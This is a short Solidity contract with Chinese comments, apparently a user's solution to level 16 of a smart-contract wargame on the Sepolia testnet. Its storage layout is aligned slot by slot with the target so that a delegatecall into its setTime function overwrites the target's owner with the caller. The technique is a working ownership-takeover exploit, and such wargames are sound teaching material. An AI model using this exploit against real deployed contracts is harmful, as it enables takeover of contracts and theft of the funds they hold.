// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// 用户在 Sepolia 上实际通关用的帮手（第 16 关），与执行动手单一致：
// 变量声明顺序与主合约逐槽对齐——占位填满 0、1 号槽，
// 让自己的 owner 正好落在 2 号槽，与主合约的 owner 同号。
contract Attack {
    address public timeZone1Library; // 0 号槽（占位）
    address public timeZone2Library; // 1 号槽（占位）
    address public owner; // 2 号槽——与主合约的 owner 同号
    uint256 storedTime; // 3 号槽（占位）

    function setTime(uint256) public {
        owner = msg.sender; // delegatecall 保留最初调用者，就是你
    }
}
